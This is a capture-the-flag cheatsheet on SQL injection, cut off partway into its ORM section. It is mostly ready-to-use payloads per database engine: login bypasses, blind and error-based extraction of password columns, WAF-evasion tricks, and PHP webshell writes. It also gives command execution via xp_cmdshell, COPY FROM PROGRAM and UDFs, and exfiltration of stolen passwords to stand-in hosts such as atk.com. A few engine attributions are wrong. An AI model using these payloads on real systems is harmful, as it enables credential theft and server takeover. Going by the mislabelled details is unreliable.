# SQLi + NoSQLi — Hard CTF Web Cheatsheet

> SQL Injection and NoSQL Injection in one place. Both are "data-store query injection" — same workflow (identify → fingerprint DB → enumerate → exfil → escalate), different syntax.
> CTF reality: easy = `' OR 1=1`. Hard = WAF + sandbox + blind + custom ORM + server-side JS + RCE pivot. Optimize for the hard part.

---

## 0. The CTF mental model (read this first)

A query-injection challenge has 5 walls:

1. **Reflection wall** — does input land in a query (string concat, ORM raw, `db.eval`, `$where`, Mongo `find()` body)?
2. **Engine wall** — *which* DB? (MySQL ≠ Postgres ≠ MSSQL ≠ Oracle ≠ SQLite ≠ MongoDB ≠ Couch ≠ Redis ≠ Elastic). Payloads do **not** port.
3. **Injection-type wall** — in-band? error? UNION? blind boolean? blind time? OOB? Which channel can you actually read?
4. **Filter wall** — WAF/keyword/regex denylist (`UNION`, `SELECT`, `'`, space, `--`, `/**/`, `0x`, etc.).
5. **Sandbox/privilege wall** — what does the DB user *let you* do? File read? `xp_cmdshell`? `COPY FROM PROGRAM`? `LOAD_FILE`? UDF? Stacked queries enabled?

Hard CTF = walls 3+4+5 stacked. Easy CTF = wall 1 only. **Fingerprint *before* throwing payloads.**

### What it looks like in a challenge

- Login form / search / filter / sort / id param / cookie / header (User-Agent, X-Forwarded-For, Referer) reflected into a query.
- Error pages echoing SQL fragments (`syntax error near '...'`, `MySQLSyntaxErrorException`, `pq: syntax`, `ORA-00933`, `unrecognized token`, `BadValueError`, `MongoError`).
- A JSON API where `{"user":"a","pass":"b"}` becomes `db.users.find({user:a, pass:b})` (Mongo).
- A "feature" that lets you craft a search query (`q=`, `filter=`, `where=`, `sort=`).
- An admin/export feature that streams rows.
- GraphQL endpoint where a field reaches Mongo `aggregate` / `pipeline`.
- Bulk-import feature that parses CSV into INSERT.
- WAF blocks `'` and `UNION` but allows `--`, comments, JSON nested objects.

### Identification signals

- Diff in response between `id=1`, `id=1'`, `id=1''`, `id=1-0`, `id=1/0` (PG=div-by-zero error; MySQL=NaN warning).
- Truthy/falsy diff: `id=1 AND 1=1` vs `id=1 AND 1=2`.
- Time diff: `id=1 AND SLEEP(5)` vs `id=1 AND SLEEP(0)`.
- Error class in response leaks DB fingerprint.
- JSON body where wrapping a value in an object (`{"$ne":1}`) changes behaviour = Mongo.
- Operator chars (`$ne`, `$gt`, `$where`, `$regex`) survive unfiltered = NoSQL operator injection.

---

# PART A — SQL INJECTION

---

## 1. Detection — universal probes

Run in order, cheapest → loudest:

### 1.1 Polyglot oracle

```
'"`{
\
)#)<)/)\/  -- /*'/*"
'||1--+
1' AND '1'='1 -- -
SLEEP(0)/*
```

Send each in a separate request — record HTTP code, length, time, error.

### 1.2 String-quote test

| Probe          | Behaviour                                                   |
|----------------|-------------------------------------------------------------|
| `id=1`         | Baseline                                                    |
| `id=1'`        | Error → string context, unescaped                           |
| `id=1''`       | Same as `1` → quoted string escape works                    |
| `id=1\`        | Error → escape char interpreted                             |
| `id=1\\`       | Same as `1` → escape doubled                                |
| `id=1-0`       | Same as `1` → numeric context (math runs)                   |
| `id=2-1`       | Same as `1` → confirms numeric eval                         |
| `id=1/0`       | Div-by-zero error → fingerprints engine via error class     |
| `id=1' AND '1'='1` | Same as `1` → string sqli unfiltered                    |
| `id=1' AND '1'='2` | Diff → confirmed string sqli                            |

### 1.3 Time-based universal

| DBMS         | Sleep payload                                                |
|--------------|--------------------------------------------------------------|
| MySQL/MariaDB| `SLEEP(5)`  or  `BENCHMARK(5000000,MD5('x'))`                |
| PostgreSQL   | `pg_sleep(5)`  or  `pg_sleep_for('5 seconds')`               |
| MSSQL        | `WAITFOR DELAY '0:0:5'`                                      |
| Oracle       | `DBMS_LOCK.SLEEP(5)` / `DBMS_PIPE.RECEIVE_MESSAGE(('a'),5)`  |
| SQLite       | `RANDOMBLOB(100000000)` (CPU) / no native sleep              |
| ClickHouse   | `sleep(5)`                                                   |
| Snowflake    | `SYSTEM$WAIT(5,'SECONDS')`                                   |

Inject as: `id=1 AND <sleep>` / `id=1 OR <sleep>` / `id=1' AND <sleep> -- -`.

### 1.4 Error fingerprint

| Error fragment                                       | DBMS                |
|------------------------------------------------------|---------------------|
| `You have an error in your SQL syntax`               | MySQL/MariaDB       |
| `Warning: mysql_*`                                   | MySQL (PHP)         |
| `MySQLSyntaxErrorException`                          | MySQL (Java)        |
| `Unknown column`                                     | MySQL/MariaDB       |
| `PG::SyntaxError` / `pq: syntax error`               | PostgreSQL          |
| `ERROR: unterminated quoted string`                  | PostgreSQL          |
| `Microsoft SQL Server` / `[ODBC SQL Server`          | MSSQL               |
| `Unclosed quotation mark`                            | MSSQL               |
| `Conversion failed when converting`                  | MSSQL (error trick) |
| `ORA-00933` / `ORA-00921` / `ORA-01756`              | Oracle              |
| `SQLite/JDBCDriver` / `sqlite3.OperationalError`     | SQLite              |
| `unrecognized token`                                 | SQLite              |
| `SQLITE_ERROR: near "..."`                           | SQLite              |
| `DB2 SQL Error` / `SQL0104N`                         | DB2                 |
| `SAP DBTech JDBC`                                    | HANA                |
| `Sybase message`                                     | Sybase              |

---

## 2. DBMS fingerprint decision tree

```
Send {`}                                  →  error class tells you DB (§1.4)
   ↓
   Still unsure?
   ↓
   Try DBMS-unique probes:
   - SELECT @@version          → MySQL/MSSQL
   - SELECT version()          → Postgres/MySQL/MariaDB
   - SELECT banner FROM v$version → Oracle
   - SELECT sqlite_version()   → SQLite
   - SELECT current_user       → Postgres/MySQL/Oracle
   - SELECT system_user        → MSSQL
   - SELECT user FROM dual     → Oracle
   - SELECT 1 FROM dual        → Oracle (`dual` exists)
   - SELECT 1 LIMIT 1          → MySQL/Postgres/SQLite (no dual)
   - SELECT TOP 1 1            → MSSQL
   - SELECT @@version_compile_os → MSSQL OS
   ↓
   Concat operator test (string concat differs per DB):
   - 'a'||'b'   → Postgres/Oracle/SQLite → "ab"
   - 'a'+'b'    → MSSQL → "ab"   ;  MySQL → 0
   - CONCAT('a','b') → MySQL/Postgres/MSSQL
   - 'a' 'b'    → MySQL → "ab" (implicit concat — only MySQL!)
```

### Quick fingerprint payloads (paste in 1 request)

```
?id=1' AND extractvalue(1,concat(0x7e,(SELECT @@version)))--
?id=1' AND 1=convert(int,@@version)--
?id=1 UNION SELECT NULL,version()--
?id=1 UNION SELECT NULL,banner FROM v$version--
?id=1 UNION SELECT NULL,sqlite_version()--
```

Each one errors on the wrong DB but returns version on the right one.

---

## 3. Per-DBMS deep dive

> Each block: 1) version + schema enumeration, 2) string/comment/concat syntax, 3) UNION shape, 4) blind primitives, 5) RCE / file primitives, 6) common filter bypass.

---

### 3.1 MySQL / MariaDB ⭐⭐⭐

**Comments:** `-- -` (note trailing space/dash), `#`, `/* */`.
**String concat:** `CONCAT(a,b)` or `'a' 'b'` (whitespace concat) — MariaDB also `||` if `PIPES_AS_CONCAT` set.
**String quote:** `'` or `"` (both work). Hex literal: `0x61` = `'a'`. Unicode: `_utf8 0xc2a9`.
**Stacked queries:** rarely supported via PHP/PDO (depends on driver).
**Useful tables:**

```sql
information_schema.schemata          -- DB list
information_schema.tables            -- table list
information_schema.columns           -- column list
mysql.user                           -- creds (root needed)
```

**Version + current state:**

```sql
SELECT @@version, @@version_compile_os, @@hostname, @@datadir, @@basedir;
SELECT user(), current_user(), database(), @@global.secure_file_priv;
SELECT version(), @@version_compile_os;
```

**Enumerate schemas → tables → columns → data:**

```sql
SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata;
SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database();
SELECT GROUP_CONCAT(column_name) FROM information_schema.columns WHERE table_name='users';
SELECT GROUP_CONCAT(username,0x3a,password SEPARATOR 0x0a) FROM users;
```

**Error-based exfil (MySQL ≤5.x — `extractvalue`/`updatexml`):**

```sql
' AND extractvalue(1,concat(0x7e,(SELECT @@version)))-- -
' AND updatexml(1,concat(0x7e,(SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database())),1)-- -
' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT(database(),0x3a,user(),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -
' AND JSON_KEYS((SELECT CONVERT((SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()) USING utf8)))-- -
```

**UNION-based — column-count fixup:**

```sql
' ORDER BY 1-- -        (binary-search col count)
' ORDER BY 10-- -
' UNION SELECT NULL-- -
' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -
' UNION SELECT 1,@@version,3-- -
```

If column-type mismatch errors: each NULL is type-agnostic, but for some hardened views you need matching types (`NULL` → `0` numeric or `0x00` string).

**Blind boolean:**

```sql
' AND SUBSTRING((SELECT password FROM users WHERE id=1),1,1)='a'-- -
' AND ASCII(SUBSTR((SELECT password FROM users WHERE id=1),1,1))>64-- -
' AND (SELECT password FROM users WHERE id=1) LIKE 'a%'-- -
' AND IF((SELECT MID(password,1,1) FROM users WHERE id=1)='a',1,0)-- -
```

**Blind time:**

```sql
' AND IF(SUBSTRING((SELECT password FROM users WHERE id=1),1,1)='a',SLEEP(5),0)-- -
' AND BENCHMARK(5000000,MD5(0x41))-- -
' AND IF(ASCII(SUBSTR((SELECT password FROM users WHERE id=1),1,1))>96,SLEEP(5),0)-- -
```

**OOB (MySQL Windows only via UNC):**

```sql
' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.atk.com\\a'))-- -
SELECT (SELECT @@version) INTO OUTFILE '\\\\attacker.com\\share\\v.txt';
```

**File read:**

```sql
SELECT LOAD_FILE('/etc/passwd');
' UNION SELECT NULL,LOAD_FILE('/etc/passwd'),NULL-- -
```

Requires `FILE` privilege and `@@secure_file_priv` empty or matching path.

**File write (webshell):**

```sql
SELECT '<?php system($_GET[0]);?>' INTO OUTFILE '/var/www/html/s.php';
' UNION SELECT '<?php system($_GET[0]);?>',NULL INTO OUTFILE '/var/www/html/s.php'-- -
```

Same privilege requirement. Path must be writable and not in `secure_file_priv`.

**RCE — UDF (`sys_exec`/`sys_eval`) — requires file write + plugin dir:**

```sql
SELECT @@plugin_dir;
SELECT 'hex of compiled .so' INTO DUMPFILE '/usr/lib/mysql/plugin/udf.so';
CREATE FUNCTION sys_exec RETURNS INT SONAME 'udf.so';
SELECT sys_exec('id > /tmp/o');
```

**RCE — MySQL JDBC `allowLoadLocalInfile=true` (when controlling JDBC URL — common in Spring/Java CTF):** rogue MySQL server returns crafted greeting → JDBC client reads attacker's file or triggers gadget. (See "rogue-mysql-server" tool.)

---

### 3.2 PostgreSQL ⭐⭐⭐

**Comments:** `--`, `/* */`. `--` needs newline or end-of-string.
**String concat:** `||`.
**Quote:** `'`. Dollar-quoting: `$$ ... $$` (filter-bypass gold).
**Stacked queries:** **enabled by default** in many drivers (psycopg2 supports it). Big deal.
**Useful catalogs:**

```sql
pg_database, pg_namespace, pg_class, pg_attribute, pg_roles, pg_shadow
information_schema.{schemata,tables,columns}
```

**Version:**

```sql
SELECT version();
SELECT current_user, current_database(), inet_server_addr(), inet_server_port();
SELECT current_setting('data_directory');
```

**Enumerate:**

```sql
SELECT string_agg(table_name,',') FROM information_schema.tables WHERE table_schema='public';
SELECT string_agg(column_name,',') FROM information_schema.columns WHERE table_name='users';
SELECT string_agg(usename||':'||passwd,chr(10)) FROM pg_shadow;     -- superuser only
```

**Error-based exfil:**

```sql
' AND 1=CAST((SELECT version()) AS INT)-- -
' AND 1=CAST((SELECT string_agg(table_name,',') FROM information_schema.tables) AS INT)-- -
'/cast((SELECT version()) AS numeric)-- -
```

**UNION:**

```sql
' UNION SELECT NULL,version()-- -
' UNION SELECT NULL,string_agg(table_name,',') FROM information_schema.tables-- -
```

**Blind boolean:**

```sql
' AND substr((SELECT password FROM users LIMIT 1),1,1)='a'-- -
' AND (SELECT ascii(substr(password,1,1)) FROM users LIMIT 1)>64-- -
```

**Blind time:**

```sql
' AND CASE WHEN (substr((SELECT password FROM users LIMIT 1),1,1)='a') THEN pg_sleep(5) ELSE pg_sleep(0) END-- -
'; SELECT pg_sleep(5)-- -                       (stacked)
```

**OOB (DNS):**

```sql
SELECT (SELECT password FROM users LIMIT 1) || '.atk.com' AS host;
COPY (SELECT '') TO PROGRAM 'nslookup data.atk.com';                  -- superuser
SELECT dblink('host=atk.com user=a dbname=a','SELECT 1');             -- dblink ext
```

**File read:**

```sql
CREATE TABLE t(x text);
COPY t FROM '/etc/passwd';
SELECT * FROM t;

-- superuser-only `pg_read_server_files`
SELECT pg_read_file('/etc/passwd');
SELECT pg_read_binary_file('/etc/shadow');
SELECT pg_ls_dir('/');
```

**File write:**

```sql
COPY (SELECT '<?php system($_GET[0]);?>') TO '/var/www/html/s.php';
```

**RCE — `COPY ... FROM PROGRAM` (PG ≥9.3, superuser):**

```sql
CREATE TABLE x(o text);
COPY x FROM PROGRAM 'id';
SELECT * FROM x;
DROP TABLE x;
```

**RCE — large-object loadable extension (`CREATE EXTENSION`):**

```sql
CREATE OR REPLACE FUNCTION system(cstring) RETURNS int AS '/lib/x86_64-linux-gnu/libc.so.6','system' LANGUAGE 'c' STRICT;
SELECT system('id > /tmp/o');
```

**RCE — PL/pgSQL / PL/Perl / PL/Python (when extension loaded):**

```sql
CREATE OR REPLACE FUNCTION exec(text) RETURNS text AS $$ import os; return os.popen(args[0]).read() $$ LANGUAGE plpythonu;
SELECT exec('id');
```

**RCE — Postgres 9.3+ archive_command abuse via `ALTER SYSTEM` (superuser).**

---

### 3.3 MSSQL ⭐⭐⭐

**Comments:** `--`, `/* */`.
**String concat:** `+`.
**Quote:** `'`. Bracket identifier: `[ ]`.
**Stacked queries:** supported in most drivers (Tedious/JDBC/PHP-PDO).
**Useful catalogs:**

```sql
sys.databases, sys.tables, sys.columns, sys.objects, sys.server_principals, sys.sql_logins
master..syslogins, master..sysusers
INFORMATION_SCHEMA.*
```

**Version:**

```sql
SELECT @@version;
SELECT system_user, current_user, db_name(), @@servername, @@hostname;
SELECT IS_SRVROLEMEMBER('sysadmin');
```

**Enumerate:**

```sql
SELECT name FROM master..sysdatabases;
SELECT name FROM sysobjects WHERE xtype='U';                      -- tables
SELECT name FROM syscolumns WHERE id=OBJECT_ID('users');         -- columns
SELECT name+':'+password FROM users FOR XML PATH('');             -- group_concat-like
```

**Error-based — `convert` trick:**

```sql
' AND 1=convert(int,(SELECT TOP 1 name FROM sysobjects))-- -
' AND 1=convert(int,(SELECT @@version))-- -
' AND 1=cast((SELECT db_name()) AS int)-- -
```

**UNION:**

```sql
' UNION SELECT NULL,@@version-- -
' UNION SELECT NULL,(SELECT TOP 1 name FROM sysobjects)-- -
```

**Blind boolean:**

```sql
' AND substring((SELECT password FROM users),1,1)='a'-- -
' AND ASCII(substring((SELECT TOP 1 password FROM users),1,1))>64-- -
```

**Blind time:**

```sql
'; IF substring((SELECT TOP 1 password FROM users),1,1)='a' WAITFOR DELAY '0:0:5'-- -
'; WAITFOR DELAY '0:0:5'-- -                                       (stacked)
```

**OOB DNS:**

```sql
'; DECLARE @q VARCHAR(8000); SET @q=(SELECT TOP 1 password FROM users)+'.atk.com'; EXEC('master..xp_dirtree "\\'+@q+'\share"')-- -
'; EXEC master..xp_fileexist '\\atk.com\share'-- -
```

**File read (`OPENROWSET` / `BULK INSERT`):**

```sql
SELECT * FROM OPENROWSET(BULK 'c:\windows\win.ini',SINGLE_CLOB) x;
```

**RCE — `xp_cmdshell` (sysadmin):**

```sql
'; EXEC sp_configure 'show advanced options',1; RECONFIGURE;-- -
'; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;-- -
'; EXEC xp_cmdshell 'whoami'-- -
'; EXEC master..xp_cmdshell 'powershell -enc <b64>'-- -
```

**RCE — CLR assembly (when sysadmin + CLR enabled):**

```sql
'; EXEC sp_configure 'clr enabled',1; RECONFIGURE-- -
'; CREATE ASSEMBLY a FROM <hex of .NET dll> WITH PERMISSION_SET = UNSAFE;-- -
```

**RCE — `OPENQUERY` / linked-server pivot.**

---

### 3.4 Oracle ⭐⭐

**Comments:** `--`, `/* */`.
**String concat:** `||`.
**Quote:** `'`. Tables need `FROM dual` when no real table.
**Stacked queries:** NOT supported via standard drivers.
**Useful catalogs:**

```sql
v$version, v$instance, v$database, all_tables, all_users, all_tab_columns, dba_users
```

**Version:**

```sql
SELECT banner FROM v$version;
SELECT user FROM dual;
SELECT * FROM v$instance;
SELECT instance_name, host_name FROM v$instance;
```

**Enumerate:**

```sql
SELECT table_name FROM all_tables;
SELECT column_name FROM all_tab_columns WHERE table_name='USERS';
SELECT username||':'||password FROM dba_users;        -- DBA needed
```

**Error-based — `XMLType` / `CTXSYS.DRITHSX.SN`:**

```sql
' AND 1=ctxsys.drithsx.sn(1,(SELECT banner FROM v$version WHERE rownum=1))-- -
' AND 1=utl_inaddr.get_host_address((SELECT user FROM dual))-- -
' AND XMLType('<?xml version="1.0"?><x>'||(SELECT user FROM dual)||'</x>')=1-- -
```

**UNION:**

```sql
' UNION SELECT NULL,banner FROM v$version-- -
' UNION SELECT NULL,user FROM dual-- -
```

**Blind boolean:**

```sql
' AND substr((SELECT user FROM dual),1,1)='S'-- -
```

**Blind time:**

```sql
' AND 1=(CASE WHEN (substr((SELECT user FROM dual),1,1)='S') THEN DBMS_LOCK.SLEEP(5) ELSE 1 END)-- -
' AND 1=DBMS_PIPE.RECEIVE_MESSAGE(('a'),5)-- -                          (works as non-DBA)
```

**OOB DNS:**

```sql
' AND utl_inaddr.get_host_address((SELECT password FROM users WHERE rownum=1)||'.atk.com')-- -
' AND DBMS_LDAP.INIT((SELECT password FROM users WHERE rownum=1)||'.atk.com',80)-- -
' AND utl_http.request('http://atk.com/?='||(SELECT password FROM users WHERE rownum=1))-- -
```

**RCE — Java stored proc (DBA):**

```sql
CREATE OR REPLACE AND COMPILE JAVA SOURCE NAMED "JR" AS
import java.lang.*; import java.io.*;
public class JR { public static String run(String c) throws Exception {
  Process p = Runtime.getRuntime().exec(c); ...
}};
```

---

### 3.5 SQLite ⭐⭐

**Comments:** `--`, `/* */`.
**String concat:** `||`.
**Quote:** `'`.
**Stacked queries:** usually not supported via prepared statements; some drivers (Node `sqlite3`) allow `.exec()`.
**Catalog:** `sqlite_master`.

**Version:**

```sql
SELECT sqlite_version();
PRAGMA database_list;
```

**Enumerate:**

```sql
SELECT name FROM sqlite_master WHERE type='table';
SELECT sql FROM sqlite_master WHERE name='users';        -- gets CREATE TABLE = column defs
SELECT group_concat(name) FROM pragma_table_info('users');
```

**Error-based — abuse `load_extension` or weird types:**

```sql
' AND CAST((SELECT sql FROM sqlite_master) AS INT)-- -
' AND 1=likely(zeroblob((SELECT length(sql) FROM sqlite_master LIMIT 1)))-- -
```

**Blind boolean:**

```sql
' AND substr((SELECT password FROM users LIMIT 1),1,1)='a'-- -
```

**Blind time (no sleep — burn CPU):**

```sql
' AND CASE WHEN (substr((SELECT password FROM users LIMIT 1),1,1)='a') THEN randomblob(100000000) ELSE 0 END-- -
' AND CASE WHEN (... condition ...) THEN like('ABCDEFG',upper(hex(randomblob(800000000)))) ELSE 0 END-- -
```

**RCE via `load_extension` (when enabled — rare):**

```sql
SELECT load_extension('/tmp/evil.so');
```

**RCE via `ATTACH DATABASE` write + reopen of webshell file:**

```sql
ATTACH DATABASE '/var/www/html/s.php' AS pwn;
CREATE TABLE pwn.exp(c TEXT);
INSERT INTO pwn.exp VALUES('<?php system($_GET[0]);?>');
```

Then visit `/s.php?0=id`. (SQLite writes the file as a DB — but PHP still parses leading `<?php`.)

---

### 3.6 Others (rare in CTF — keep brief)

- **DB2**: `SYSIBM.SYSDUMMY1`, errors `SQL0104N`. Comments `--`.
- **Sybase / SAP ASE**: similar to MSSQL, `select @@version`, `WAITFOR DELAY '0:0:5'`.
- **HANA**: `SELECT VERSION FROM M_DATABASE;` errors `SAP DBTech JDBC`.
- **ClickHouse**: `SELECT version()`, `SELECT sleep(5)`, `system.tables`/`system.columns`. `FORMAT JSON` for nice output.
- **Snowflake**: `SYSTEM$WAIT(5,'SECONDS')`, `SHOW TABLES`, `SHOW COLUMNS`.
- **BigQuery**: `SELECT @@version_info`, `INFORMATION_SCHEMA.COLUMNS`.
- **CockroachDB**: behaves like Postgres.

---

## 4. Injection types — channels

| Type            | When to use                                  | Cost (req/byte)                |
|-----------------|----------------------------------------------|--------------------------------|
| **In-band**     | Output reflected in HTTP body (UNION)        | 1 req for full data            |
| **Error-based** | Errors leak query results in response        | 1 req per ~200 chars (extractvalue cap) |
| **Boolean blind** | Truthy/falsy diff (page length, status)    | 1 req per *bit* (~8 per char)  |
| **Time blind**  | Only time diff observable                    | ~8 req per char, slower        |
| **OOB**         | No response, but DB can DNS/HTTP             | 1 req for full data            |

Pick the cheapest channel that works. Many hard challenges *force* blind by HTML-escaping or by 302-redirecting the response.

### 4.1 UNION-based — column count & type matching

```sql
' ORDER BY 1-- -      (no error)
' ORDER BY 2-- -      (no error)
' ORDER BY 99-- -     (error → cols between 2 and 99)
' ORDER BY 50-- -     (binary search)
```

Once count known:

```sql
' UNION SELECT 'a','b','c'-- -      (find which col reflects + accepts string)
' UNION SELECT 1,2,3-- -            (find which accepts int)
' UNION SELECT NULL,@@version,NULL-- -
```

**Type-cast tricks when col is strict-typed:**

```sql
' UNION SELECT CAST(@@version AS CHAR), NULL-- -
' UNION SELECT NULL, NULL UNION SELECT 'a','b'-- -
' UNION ALL SELECT NULL...
```

### 4.2 Error-based templates

MySQL:
```
extractvalue(1,concat(0x7e,(<query>)))
updatexml(1,concat(0x7e,(<query>)),1)
(SELECT 1 FROM(SELECT COUNT(*),CONCAT((<query>),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)
exp(~(SELECT * FROM (<query>)x))
GTID_SUBSET((<query>),0)
JSON_EXTRACT((<query>),0)
```

Postgres:
```
CAST((<query>) AS int)
(SELECT 1 FROM XMLTYPE((<query>)))
```

MSSQL:
```
CONVERT(int,(<query>))
CAST((<query>) AS int)
```

Oracle:
```
ctxsys.drithsx.sn(1,(<query>))
XMLType('<x>'||(<query>)||'</x>')
utl_inaddr.get_host_address((<query>))
```

### 4.3 Boolean blind — char-by-char

Use `SUBSTRING(col,n,1)` per DBMS:

| DBMS    | Substring         |
|---------|-------------------|
| MySQL   | `SUBSTRING(s,n,1)` or `MID(s,n,1)` |
| Postgres| `SUBSTR(s,n,1)`   |
| MSSQL   | `SUBSTRING(s,n,1)`|
| Oracle  | `SUBSTR(s,n,1)`   |
| SQLite  | `SUBSTR(s,n,1)`   |

Bit-by-bit (faster than char comparison — log₂(256)=8 reqs/char):

```sql
' AND ASCII(SUBSTR((SELECT password FROM users LIMIT 1),1,1))&1=1-- -
' AND ASCII(SUBSTR(...,1,1))&2=2-- -
... (8 bits)
```

Binary search (8 reqs/char):

```sql
' AND ASCII(SUBSTR(...,1,1))>64-- -
' AND ASCII(SUBSTR(...,1,1))>96-- -
...
```

### 4.4 Time blind — same as boolean but wrap in `IF`/`CASE`+sleep

Use 2× the median noise as threshold. Repeat each request 2-3× to denoise.

### 4.5 Out-of-band

| DBMS    | OOB primitive                                       |
|---------|-----------------------------------------------------|
| MySQL   | `LOAD_FILE('\\\\dns.atk.com\\share')` (Windows only)|
| Postgres| `COPY FROM PROGRAM 'nslookup ...'` (superuser); `dblink` |
| MSSQL   | `xp_dirtree`, `xp_fileexist`                        |
| Oracle  | `utl_http`, `utl_inaddr`, `DBMS_LDAP.INIT`          |

---

## 5. Authentication bypass

### 5.1 Classic

```sql
admin'-- -
admin'#
admin' OR '1'='1'-- -
admin' OR 1=1-- -
' OR 'a'='a
" OR ""="
') OR ('1'='1
admin') OR ('1'='1'-- -
admin'/*
admin'||1#
admin'||(SELECT 1)--
admin' OR 1 LIMIT 1-- -
```

### 5.2 Quote-aware

When `'` is filtered but `"` is not, or vice versa — swap. When both filtered, look for numeric login (`uid=`).

### 5.3 Hash bypass (MD5/SHA NULL byte / magic strings)

Some apps compare passwords as `MD5(input)='<stored>'`. Inject *hash collision* candidates only if hash is `0e...` (PHP loose `==`).

### 5.4 Second-order

Register `admin'-- -` as a *username*; later, the app builds another query with it unquoted → injection fires at password-change time.

### 5.5 Multi-step / stacked

```sql
';INSERT INTO users(username,password,is_admin) VALUES('a','a',1)-- -
```

### 5.6 Truncation bypass (MySQL strict mode off)

Pad with spaces so `'admin                              x'` becomes `'admin'` on insert; later login as `admin`.

---

## 6. WAF / Filter bypass arsenal

### 6.1 Whitespace alternatives

| Allowed | Why                                  |
|---------|--------------------------------------|
| `/**/`  | C-style comment                      |
| `+`     | URL-decoded space                    |
| `%09`   | Tab                                  |
| `%0a`   | Newline (MySQL accepts)              |
| `%0b`   | Vtab (MySQL)                         |
| `%0c`   | Form feed                            |
| `%0d`   | CR                                   |
| `%a0`   | Latin-1 NBSP (sometimes)             |
| `()`    | `SELECT(1)FROM(users)`               |
| Comment splits | `SE/**/LECT`                  |

### 6.2 Keyword bypass

| Blocked   | Bypass                                                       |
|-----------|--------------------------------------------------------------|
| `SELECT`  | `SeLeCt` (case), `SE%00LECT`, `SE/**/LECT`, `SEL/*!*/ECT`    |
| `UNION`   | `UNION ALL`, `UN/**/ION`, `UN%a0ION`, MySQL `0 UNION`        |
| `OR`/`AND`| `||`, `&&`, `XOR`, `NOT`, `BETWEEN`, `IN()`, `^`, `LIKE`     |
| `=`       | `LIKE`, `<>`, `BETWEEN x AND x`, `IN(x)`, `<=>`              |
| `'`       | Hex (`0x61`), `CHAR(97)`, `CONCAT(CHAR(97))`, double-quote   |
| `--`      | `#`, `/* */` to end, `; %00`                                 |
| `SLEEP`   | `BENCHMARK`, `GET_LOCK`, `RLIKE` regex DoS, `SUBSTR` heavy   |
| `INFORMATION_SCHEMA` | `INFOR%a0MATION_SCHEMA`, `(select*from(SELECT * FROM information_schema.tables)x)`, sys.x_$schema (MySQL 5.7+), `mysql.innodb_table_stats` |
| space     | see §6.1                                                     |
| `()`      | use `JOIN` syntax instead of subquery; `IN` list             |

### 6.3 MySQL inline comments — `/*! */` executes only on MySQL

```sql
1 /*!UNION*/ /*!SELECT*/ 1,2,3
1 /*!50000UNION*/ /*!50000SELECT*/ 1,2,3      (version-gated)
```

### 6.4 Encoding tricks

- URL: `%27` → `'`, `%20` → space, `%2f%2a` → `/*`.
- Double URL: `%2527` → `'` (after 2 decodes).
- Unicode: `'` → `'` (some parsers normalize).
- Mixed: `%27` works in path but not query (driver-dependent).
- Wide-char: `%a7%27` in GBK-encoded MySQL (classic Chinese-bypass).

### 6.5 Cookie/header injection

When body params are WAF-filtered, the same param echoed from a header (`Cookie`, `User-Agent`, `Referer`, `X-Forwarded-For`) may bypass the WAF rule set entirely.

### 6.6 HTTP parameter pollution (HPP)

```
?id=1&id=UNION SELECT...
```

If the app uses one parser (last value) and the WAF uses another (first value), HPP slips past.

### 6.7 JSON-in-SQL (ORM raw)

When app parses `{"id":"1","extra":"' OR 1=1--"}` and the WAF only inspects top-level keys.

### 6.8 No-comma bypass (when `,` blocked in WHERE)

```sql
' UNION SELECT * FROM (SELECT 1)a JOIN (SELECT 2)b JOIN (SELECT 3)c-- -
' UNION SELECT * FROM (SELECT 1)a,(SELECT 2)b-- -        (comma form)
SELECT password FROM users WHERE id IN (1) LIMIT 1 OFFSET 0       (no comma)
```

### 6.9 No-quote bypass

```sql
SELECT password FROM users WHERE username=0x61646d696e         -- admin in hex
SELECT password FROM users WHERE username=CHAR(97,100,109,105,110)
```

### 6.10 Boolean operator gymnastics

```sql
' AND IF(...) -> ' AND CASE WHEN ... THEN 1 ELSE (SELECT 1 UNION SELECT 2) END
' AND ... -> ' && ...
'  filter on AND  ->  use OR with inverted condition + LIMIT
```

### 6.11 Modern WAF (Cloudflare/Akamai/F5) generic tactics

- Lowercase keyword variants
- Comment splits
- HPP
- JSON body when path-param is filtered
- Header injection
- Slow-rate / fragmented
- Path-based: `/api/v1/products/1' OR 1=1-- -`
- HTTP/2 frame splitting (rare in CTF)

---

## 7. RCE escalation per DBMS (quick table)

| DBMS    | RCE primitive                                                              |
|---------|----------------------------------------------------------------------------|
| MySQL   | UDF (`sys_exec`), `INTO OUTFILE` webshell, JDBC rogue server (Java client) |
| Postgres| `COPY ... FROM PROGRAM`, C extension `system()`, PL/Python/Perl, archive_command |
| MSSQL   | `xp_cmdshell`, CLR assembly, `sp_OACreate` (older), linked-server pivot    |
| Oracle  | Java stored proc, `dbms_scheduler` job calling `extjob`, JVM oxploit       |
| SQLite  | `load_extension`, `ATTACH` webshell write, `pragma temp_store_directory`   |

---

## 8. File read/write per DBMS (quick table)

| DBMS    | Read                                       | Write                                  |
|---------|--------------------------------------------|----------------------------------------|
| MySQL   | `LOAD_FILE('/path')`                       | `... INTO OUTFILE '/path'`             |
| Postgres| `pg_read_file`, `COPY t FROM '/path'`      | `COPY (SELECT ...) TO '/path'`         |
| MSSQL   | `OPENROWSET(BULK ...)`                     | `BULK INSERT` (read), few direct writes; via xp_cmdshell |
| Oracle  | `UTL_FILE.GET_LINE`                        | `UTL_FILE.PUT_LINE`                    |
| SQLite  | `readfile()` (CLI ext), `load_extension`   | `writefile()`, `ATTACH DATABASE`       |

---

## 9. Second-order / stored / header SQLi

- **Second-order**: payload stored in DB during step A; query that re-uses it (step B) is unparameterized → fires later.
- **Stored**: row stored with payload re-rendered in admin panel.
- **Header**: User-Agent / Referer / X-Forwarded-For / Cookie → logged to DB without param binding.
- **Mass-assignment via SQL**: ORM `update_attributes(params[:user])` builds dynamic UPDATE — if any column accepts user input, can write `is_admin=1`.

---

## 10. ORM-specific injection

| ORM             | Sink patterns                                                |
|-----------------|--------------------------------------------------------------|
